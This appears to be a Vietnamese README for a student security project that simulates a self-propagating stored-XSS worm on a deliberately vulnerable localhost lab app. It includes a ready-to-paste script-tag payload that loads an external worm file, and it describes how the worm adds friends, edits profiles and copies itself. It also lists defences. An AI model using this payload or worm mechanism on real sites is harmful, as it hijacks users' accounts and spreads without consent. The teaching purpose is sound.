# Self-Propagation XSS Worm — Bài tập giữa kỳ An toàn máy tính

Nghiên cứu và **mô phỏng an toàn** cơ chế một *Self-Propagation XSS Worm* khai thác lỗ hổng **Stored XSS** trên trường **Brief Description** (giới hạn 250 ký tự) của hồ sơ người dùng, sử dụng kỹ thuật tham chiếu JavaScript bên ngoài (*link-based worm*).

> ⚠️ **Phạm vi & an toàn.** Đây là bài tập học thuật. Mã trong repo **chỉ mô phỏng cục bộ trên dữ liệu giả lập** và **host tĩnh trên localhost** — **không** tấn công hệ thống thật, **không** gửi request sửa hồ sơ/kết bạn của người dùng thật, **không** tự lan truyền ra ngoài. Lab `lab/` dựng một ứng dụng Elgg rút gọn **có lỗ hổng cố ý**, chỉ bind `127.0.0.1`, tài khoản/dữ liệu giả, phục vụ quay video demo. Không được dùng cho mục đích tấn công; mọi thử nghiệm chỉ làm trong máy/VM cô lập khi được giảng viên cho phép.

Yêu cầu gốc của giảng viên: xem [đề bài.md](đề%20bài.md).
Hướng dẫn mô phỏng tấn công đầy đủ (kịch bản quay video, giải thích mã worm, phòng chống): xem **[docs/lab_report.md](docs/lab_report.md)**.  
Đối chiếu với slide giảng viên `docs/11_Web_XSS.pdf`: lab là **bản mô phỏng độc lập** (Python + HTML/CSS/JS tự viết), giữ các khái niệm/giao diện tương tự nhưng chủ động khác về công nghệ, GUID, endpoint method, tên file worm và nội dung chèn — xem mục **1.3** trong báo cáo.

## Nhóm 3
| Thành viên | MSV | Vai trò |
|---|---|---|
| Nguyễn Đức Quang | 23001927 | Nhóm trưởng — tổng hợp, mã, mở đầu & demo |
| Nguyễn Văn Tài | 23001927 | Stored XSS, giới hạn payload, web server |
| Hà Minh Quang | 23001916 | Sơ đồ, slide, phòng chống, kết luận |

**Khai báo sử dụng AI (Mức 2 — đồng sáng tạo):** AI hỗ trợ soạn khung tài liệu, mã mô phỏng/kiểm thử và dàn ý theo thiết kế của nhóm; ý tưởng, phạm vi an toàn, phân công và kiểm thử do nhóm quyết định; nhóm biên tập, kiểm chứng và chịu trách nhiệm cuối cùng.

## Cấu trúc thư mục
```
XSS/
├── đề bài.md                  # Yêu cầu gốc của giảng viên
├── demo.py                    # Script thực nghiệm demo tự động/tương tác (5 bước)
├── demo.ps1                   # Wrapper PowerShell chạy nhanh demo
├── exploit.py                 # HTTP server cục bộ host file JS (chỉ host tĩnh, chặn path traversal)
├── lab/
│   ├── app.py                 # ỨNG DỤNG LAB: Elgg rút gọn, Stored XSS cố ý (127.0.0.1:5000)
│   ├── run_lab.py             # Chạy đồng thời app (5000) + worm server (8000)
│   └── test_lab.py            # Kiểm thử end-to-end lab (27/27 PASS)
├── webroot/
│   ├── w.js                   # Mô hình MÔ PHỎNG worm trên dữ liệu giả lập (không gọi mạng)
│   └── x.js                   # WORM THẬT cho lab: kết bạn + sửa profile + tự nhân bản
├── payload/
│   ├── brief_description.txt   # Payload link-based minh họa (47/250 ký tự)
│   ├── lab_payload.txt         # Payload dùng trong lab: http://127.0.0.1:8000/x.js (48/250)
│   └── check_length.py         # Kiểm tra độ dài payload ≤ 250
├── tests/
│   └── run_all.py              # Bộ kiểm thử cục bộ tự động (12/12 PASS)
├── docs/
│   ├── lab_report.md           # ★ Báo cáo + hướng dẫn mô phỏng tấn công, kịch bản video
│   ├── 11_Web_XSS.pdf          # Slide bài giảng của giảng viên (tài liệu đối chiếu)
│   ├── architecture.md         # Kiến trúc, cơ chế, OWASP/CWE, phòng chống, sơ đồ Mermaid
│   ├── test_cases.md           # 16 ca kiểm thử (PASS/FAIL/NOT RUN/BLOCKED)
│   ├── test_report.md          # Báo cáo kiểm thử (kết quả thật + hạn chế)
│   ├── slide_outline.md        # Dàn ý 10 slide
│   ├── slide_presentation_script.md # Kịch bản thuyết trình slide chi tiết (chia đều 3 người)
│   ├── video_script.md         # Kịch bản video < 10 phút
│   ├── demo_guide.md           # Hướng dẫn chạy demo (PowerShell, đã xác minh)
│   └── submission_checklist.md # Checklist nộp bài
└── deliverables/
    ├── computer_security_midterm.pptx   # PowerPoint 10 slide
    └── evidence/                        # Log văn bản thật của các lần chạy
```

## Yêu cầu môi trường
- **Python 3** (đã test 3.11.9) và **Node.js** (đã test v18.20.8) trong PATH.
- Không cần cài thêm thư viện (chỉ dùng thư viện chuẩn).

## Chạy lab mô phỏng tấn công (khuyên dùng để quay video)
```bash
# 1 lệnh chạy cả ứng dụng nạn nhân (5000) và web server attacker (8000)
python3 lab/run_lab.py

# Mở http://127.0.0.1:5000/ — tài khoản: samy / alice / boby (mật khẩu: seed)
# Payload dán vào Brief description của samy:
#   <script src=http://127.0.0.1:8000/x.js></script>
# Đặt lại dữ liệu: http://127.0.0.1:5000/lab/reset

# Kiểm thử end-to-end (27/27 PASS)
python3 lab/test_lab.py
```
Kịch bản từng bước + lời thoại + ảnh cần chụp: [docs/lab_report.md](docs/lab_report.md).

## Chạy nhanh mô phỏng cũ (Windows PowerShell)
```powershell
# 1) Kiểm tra độ dài payload (≤ 250)
python payload/check_length.py

# 2) Chạy mô hình mô phỏng worm (trên dữ liệu giả lập, chỉ ghi log)
node webroot/w.js

# 3) Host file w.js trên localhost (Ctrl+C để dừng)
python exploit.py --port 8000 --bind 127.0.0.1
#   → mở http://127.0.0.1:8000/w.js

# 4) Chạy toàn bộ kiểm thử cục bộ
python tests/run_all.py
```
Chi tiết từng bước + xử lý lỗi: [docs/demo_guide.md](docs/demo_guide.md).

## Kết quả kiểm thử cục bộ
- `python3 lab/test_lab.py` → **27/27 PASS**: đăng nhập, search/Members, CSRF token, lưu payload Brief (48/250), render nguyên văn, worm kết bạn + đổi About me + tự nhân bản, lan truyền Samy → Alice → Boby, chặn CSRF sai (403), chặn brief > 250 (413), reset, cú pháp và logic `x.js`.
- `python tests/run_all.py` → **12/12 PASS**: cú pháp Python/JS, độ dài payload mô phỏng cũ (47/250), mô phỏng worm đủ các bước, HTTP server (200 + `Content-Type` + khớp đĩa + 404 + **chặn path traversal**), và **w.js không gọi mạng thực**.

Lab `lab/` đã được kiểm chứng thật trong trình duyệt headless Chromium: nạn nhân mở profile chứa payload → trình duyệt tải `x.js`, gửi `POST /action/friends/add` + `POST /action/profile/edit`, hồ sơ bị đổi đúng nội dung MSV. Chi tiết + kịch bản quay video: [docs/lab_report.md](docs/lab_report.md).

## Tóm tắt kỹ thuật
- **Lỗ hổng:** Stored XSS — OWASP **A03:2021 Injection**, **CWE-79**. Worm = XSS (CWE-79) + **CSRF (CWE-352)**.
- **Vượt giới hạn 250 ký tự:** không nhúng toàn bộ mã; chỉ đặt con trỏ `<script src=...>` tới file `w.js` ngoài.
- **Phòng chống:** output encoding · sanitization · Content Security Policy · anti-CSRF + `SameSite`. Lưu ý: `HttpOnly` **không đủ** vì worm chạy same-origin, trình duyệt tự đính cookie vào request.

Phân tích đầy đủ + sơ đồ: [docs/architecture.md](docs/architecture.md).

## Ghi chú
- File PowerPoint chưa được QA trực quan bằng công cụ render trong môi trường tạo — nên **mở bằng PowerPoint để kiểm bố cục** trước khi dùng.
- IP `10.0.2.5` trong payload là **placeholder** minh họa, cần thay bằng IP server lab khi có môi trường.
